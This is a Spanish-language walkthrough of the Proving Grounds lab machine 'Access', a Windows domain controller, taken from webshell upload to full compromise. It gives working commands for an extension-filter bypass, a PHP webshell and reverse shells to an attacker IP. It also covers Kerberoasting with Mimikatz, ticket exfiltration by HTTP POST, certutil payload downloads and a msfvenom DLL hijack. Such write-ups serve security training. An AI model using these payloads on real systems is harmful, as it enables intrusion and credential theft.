---
icon: windows
---

# Access

### Resumen

#### Detalles

| Campo                 | Detalle         |
| --------------------- | --------------- |
| **Nombre**            | Access          |
| **Sistema Operativo** | Windows         |
| **Plataforma**        | Proving Grounds |
| **Fecha**             | 09/12/2026      |
| **IP Objetivo**       | 192.168.104.187 |

#### Executive Summary

La máquina **Access** es un Controlador de Dominio de `access.offsec` que además publicaba una web de venta de entradas en **Apache 2.4.48** con **PHP 8.0.7**. El formulario de compra permitía subir una imagen con una validación de extensiones incompleta, que se saltó añadiendo puntos al final del nombre del fichero. Así se subió una webshell PHP y se obtuvo ejecución de comandos como `svc_apache`.

Desde esa cuenta se identificó el SPN `MSSQLSvc/DC.access.offsec` de la cuenta `svc_mssql`, vulnerable a **Kerberoasting**. Se solicitó y exportó su ticket, se crackeó con `rockyou.txt` y se recuperó la contraseña `trustno1`. Como `svc_mssql` no podía conectarse por WinRM, se usó **RunasCs** para obtener una shell con esa cuenta.

La cuenta `svc_mssql` tenía el privilegio **SeManageVolumePrivilege**, que se abusó para obtener control total sobre el volumen `C:\` y sustituir `tzres.dll` en `C:\Windows\System32\wbem\` por una DLL maliciosa. Al ejecutar `systeminfo` la DLL se cargó y devolvió una shell como `NT AUTHORITY\NETWORK SERVICE`, con la que se leyó la flag de **Administrator**.

**Impacto:** compromiso total del Controlador de Dominio, debido a una validación insuficiente en la subida de ficheros, una cuenta de servicio con SPN y contraseña débil, y la asignación de SeManageVolumePrivilege a una cuenta de servicio.

#### Técnicas

* Unrestricted File Upload (trailing dots extension bypass)
* Kerberoasting (Invoke-Mimikatz)
* Password Cracking (john)
* SeManageVolumePrivilege Abuse (tzres.dll)

### Information Gathering

#### Port Scanning

##### TCP

Port discovering y detección de servicios y versiones

```bash
sudo nmap -sSVC -Pn -n --min-rate 5000 -p- -vv 192.168.104.187 -oG allPorts -oN fullScan
```

| Puerto     | Servicio    | Versión                                                                                        |
| ---------- | ----------- | ---------------------------------------------------------------------------------------------- |
| 53/tcp     | dns         | Simple DNS Plus                                                                                |
| 80/tcp     | http        | Apache httpd 2.4.48 ((Win64) OpenSSL/1.1.1k PHP/8.0.7)                                         |
| 88/tcp     | kerberos    | Microsoft Windows Kerberos                                                                     |
| 135/tcp    | msrpc       | Microsoft Windows RPC                                                                          |
| 139/tcp    | netbios     | Microsoft Windows netbios-ssn                                                                  |
| 389/tcp    | ldap        | Microsoft Windows Active Directory LDAP (Domain: access.offsec, Site: Default-First-Site-Name) |
| 443/tcp    | https       | Apache httpd 2.4.48 ((Win64) OpenSSL/1.1.1k PHP/8.0.7)                                         |
| 445/tcp    | smb         |                                                                                                |
| 464/tcp    | kpasswd5    |                                                                                                |
| 593/tcp    | ncacn\_http | Microsoft Windows RPC over HTTP 1.0                                                            |
| 636/tcp    | ldaps       |                                                                                                |
| 3268/tcp   | ldap        | Microsoft Windows Active Directory LDAP (Domain: access.offsec, Site: Default-First-Site-Name) |
| 3269/tcp   | ldaps       |                                                                                                |
| 5985/tcp   | winrm       | Microsoft HTTPAPI httpd 2.0 (SSDP/UPnP)                                                        |
| 9389/tcp   | mc-nmf      | .NET Message Framing                                                                           |
| 47001/tcp  | http        | Microsoft HTTPAPI httpd 2.0 (SSDP/UPnP)                                                        |
| 49664+/tcp | msrpc       | Microsoft Windows RPC                                                                          |

<figure><img src="../../../.gitbook/assets/Dominio access.offsec en la salida de nmap.png" alt="Dominio access.offsec en la salida de nmap"><figcaption><p>Dominio access.offsec en la salida de nmap</p></figcaption></figure>

El conjunto DNS + Kerberos + LDAP + SMB identifica la máquina como Controlador de Dominio de `access.offsec`.

#### Enumeration

##### Web

Identificación de las tecnologías de la web

```bash
whatweb -a 3 http://192.168.104.187
```

```
http://192.168.104.187 [200 OK] Apache[2.4.48], Bootstrap, HTTPServer[Apache/2.4.48 (Win64) OpenSSL/1.1.1k PHP/8.0.7], PHP[8.0.7], Title[Access The Event]
```

* La web es la página de un evento ("The Event") con una sección de venta de entradas

<figure><img src="../../../.gitbook/assets/Página principal de access.offsec.png" alt="Página principal de access.offsec"><figcaption><p>Página principal de access.offsec</p></figcaption></figure>

* El botón "Buy Now" abre un formulario que permite subir una imagen, procesado por `Ticket.php`

<figure><img src="../../../.gitbook/assets/Formulario de compra de entradas con subida de imagen.png" alt="Formulario de compra de entradas con subida de imagen"><figcaption><p>Formulario de compra de entradas con subida de imagen</p></figcaption></figure>

* Al intentar subir una webshell `.php` el servidor la rechaza por la extensión

<figure><img src="../../../.gitbook/assets/Mensaje de extensión no permitida en Ticket.php.png" alt="Mensaje de extensión no permitida en Ticket.php"><figcaption><p>Mensaje de extensión no permitida en Ticket.php</p></figcaption></figure>

Fuzzing de directorios

```bash
ffuf -w /usr/share/wordlists/seclists/Discovery/Web-Content/raft-medium-directories.txt -u http://access.offsec/FUZZ
```

```
uploads                 Status: 301
assets                  Status: 301
forms                   Status: 301
webalizer               Status: 403
phpmyadmin              Status: 403
```

**Resultado:** El directorio `/uploads` permite directory listing y es donde se almacenan los ficheros subidos desde el formulario.

### Explotación

#### Foothold

* **Vulnerabilidades:** Unrestricted File Upload (bypass de la lista de extensiones con puntos finales) > Kerberoasting (`svc_mssql`) + Weak Password
* **Exploit:** `Invoke-Mimikatz`, `kirbi2john`, `john`, [RunasCs](https://github.com/antonioCoco/RunasCs)
* **Procedimiento:**

1. **Bypass del filtro de extensiones**: se prueban varias variantes del nombre del fichero hasta encontrar una que el filtro no bloquee y que Apache siga interpretando como PHP.

```
a.phP                          -> No permitido
webshell.png.php               -> No permitido
.pht .php2 .phar .inc .php4 .php5 -> No permitido
.module .ctp .html             -> Se suben, pero no interpretan PHP
a.php.....                     -> Éxito
```

Windows elimina los puntos finales al guardar el fichero, así que `a.php.....` pasa el filtro y queda en disco como `a.php`. La webshell subida:

```php
<?php
    if(isset($_GET['cmd']))
    {
        system($_GET['cmd']);
    }
?>
```

<figure><img src="../../../.gitbook/assets/Ejecución de whoami en -uploads-a.php como access-svc_apache.png" alt="Ejecución de whoami en /uploads/a.php como access\svc_apache"><figcaption><p>Ejecución de whoami en /uploads/a.php como access\svc_apache</p></figcaption></figure>

Se obtuvo ejecución de comandos como: `access\svc_apache`

2. **Reverse shell como svc\_apache**: se ejecuta desde la webshell una reverse shell de PowerShell codificada en base64.

```bash
# Máquina atacante
rlwrap -Acr netcat -lvnp 9401
```

```powershell
# Máquina víctima (desde la webshell)
powershell -e <reverse shell PowerShell en base64 hacia 192.168.45.168:9401>
```

<figure><img src="../../../.gitbook/assets/Reverse shell recibida como access-svc_apache.png" alt="Reverse shell recibida como access\svc_apache"><figcaption><p>Reverse shell recibida como access\svc_apache</p></figcaption></figure>

3. **Búsqueda de SPNs**: `svc_apache` no tenía privilegios interesantes, por lo que se enumeran las cuentas con SPN del dominio.

```powershell
setspn.exe -Q */*
```

```
CN=MSSQL,CN=Users,DC=access,DC=offsec
	MSSQLSvc/DC.access.offsec
```

Se obtuvo el SPN: `MSSQLSvc/DC.access.offsec` (cuenta `svc_mssql`)

4. **Kerberoasting**: se solicita un TGS para el SPN y se comprueba con `klist` que queda en caché cifrado con RC4.

```powershell
New-Object System.IdentityModel.Tokens.KerberosRequestorSecurityToken -ArgumentList "MSSQLSvc/DC.access.offsec"
klist
```

```
#1>	Client: svc_apache @ ACCESS.OFFSEC
	Server: MSSQLSvc/DC.access.offsec @ ACCESS.OFFSEC
	KerbTicket Encryption Type: RSADSI RC4-HMAC(NT)
```

5. **Exportación del ticket con Mimikatz**: se descarga `Invoke-Mimikatz.ps1` y se exportan los tickets de la sesión a ficheros `.kirbi`.

```powershell
certutil -urlcache -f http://192.168.45.168:8000/Invoke-Mimikatz.ps1 Invoke-Mimikatz.ps1
Import-Module .\Invoke-Mimikatz.ps1 -Force
Invoke-Mimikatz -Command '"kerberos::list /export"'
```

6. **Transferencia del ticket a la máquina atacante**: se usa [upload-server](https://github.com/frxn4f/upload-server) para recibir el fichero por HTTP POST.

```bash
# Máquina atacante
upload-server 8082 --dir files
```

```powershell
# Máquina víctima
iwr 'http://192.168.45.168:8082/upload' -Method Post -ContentType 'application/octet-stream' -InFile '1-40a10000-svc_apache@MSSQLSvc~DC.access.offsec-ACCESS.OFFSEC.kirbi' -Headers @{ 'X-Filename' = 'svc_mssql.kirbi' }
```

7. **Se crackea el ticket con el diccionario `rockyou.txt`**

```bash
kirbi2john svc_mssql.kirbi > ../hashes/svc_mssql.hash
john svc_mssql.hash --wordlist=/usr/share/wordlists/rockyou.txt
```

```
trustno1         (?)
```

_Credenciales obtenidas:_ `svc_mssql:trustno1`

8. **Shell como svc\_mssql con RunasCs**: el acceso por WinRM falla porque `svc_mssql` no pertenece al grupo `Remote Management Users`, así que se lanza una shell con sus credenciales desde la sesión de `svc_apache`.

```powershell
certutil -f -urlcache http://192.168.45.168:8000/Invoke-RunasCs.ps1 Invoke-RunasCs.ps1
Import-Module ./Invoke-RunasCs.ps1 -Force
Invoke-RunasCs svc_mssql trustno1 whoami
```

```
access\svc_mssql
```

```bash
# Máquina atacante
rlwrap -Acr netcat -lvnp 9402
```

```powershell
# Máquina víctima
Invoke-RunasCs -U svc_mssql -Password trustno1 -Command "cmd.exe" -Remote 192.168.45.168:9402
```

<figure><img src="../../../.gitbook/assets/Shell como svc_mssql con SeManageVolumePrivilege en whoami -priv.png" alt="Shell como svc_mssql con SeManageVolumePrivilege en whoami /priv"><figcaption><p>Shell como svc_mssql con SeManageVolumePrivilege en whoami /priv</p></figcaption></figure>

Se obtuvo una shell como: `access\svc_mssql`

* **Evidencia:** (`local.txt`)

<figure><img src="../../../.gitbook/assets/Lectura de local.txt en el escritorio de svc_mssql.png" alt="Lectura de local.txt en el escritorio de svc_mssql"><figcaption><p>Lectura de local.txt en el escritorio de svc_mssql</p></figcaption></figure>

#### Privesc

La cuenta `svc_mssql` tenía asignado `SeManageVolumePrivilege` (aparece como `Disabled`, pero el exploit lo habilita). Este privilegio permite modificar los permisos del volumen `C:\` y dar control total a los usuarios sobre todo el disco, incluido `System32`.

* **Vulnerabilidad:** SeManageVolumePrivilege Abuse > DLL Hijacking (`tzres.dll`)
* **Exploit:** https://github.com/CsEnox/SeManageVolumeExploit
* **Procedimiento:**

1. **Generación de la DLL maliciosa**: se crea con `msfvenom` una DLL con una reverse shell al puerto 80.

```bash
msfvenom -p windows/shell_reverse_tcp LHOST=192.168.45.168 LPORT=80 -f dll > tzres.dll
```

2. **Abuso de SeManageVolumePrivilege**: se ejecuta el exploit, que cambia los permisos del volumen para dar acceso de escritura sobre `C:\`.

```powershell
certutil -urlcache -f http://192.168.45.168:8000/SeManageVolumeExploit.exe
./SeManageVolumeExploit.exe
```

```
Entries changed: 929
DONE
```

3. **DLL Hijacking de tzres.dll**: se coloca la DLL en `C:\Windows\System32\wbem\` y se ejecuta `systeminfo`, que la carga al consultar WMI.

```bash
# Máquina atacante
sudo rlwrap -Acr netcat -lvnp 80
```

```powershell
# Máquina víctima
certutil -urlcache -f http://192.168.45.168:8000/tzres.dll tzres.dll
move tzres.dll C:\Windows\System32\wbem\tzres.dll
systeminfo
```

Se obtuvo una shell como: `nt authority\network service`

* **Evidencia:** (`proof.txt`)

<figure><img src="../../../.gitbook/assets/Shell como network service y lectura de proof.txt de Administrator.png" alt="Shell como network service y lectura de proof.txt de Administrator"><figcaption><p>Shell como network service y lectura de proof.txt de Administrator</p></figcaption></figure>

#### Notes

* Hay que añadir `access.offsec` al `/etc/hosts` apuntando a `192.168.104.187` (la web se navegó por nombre).
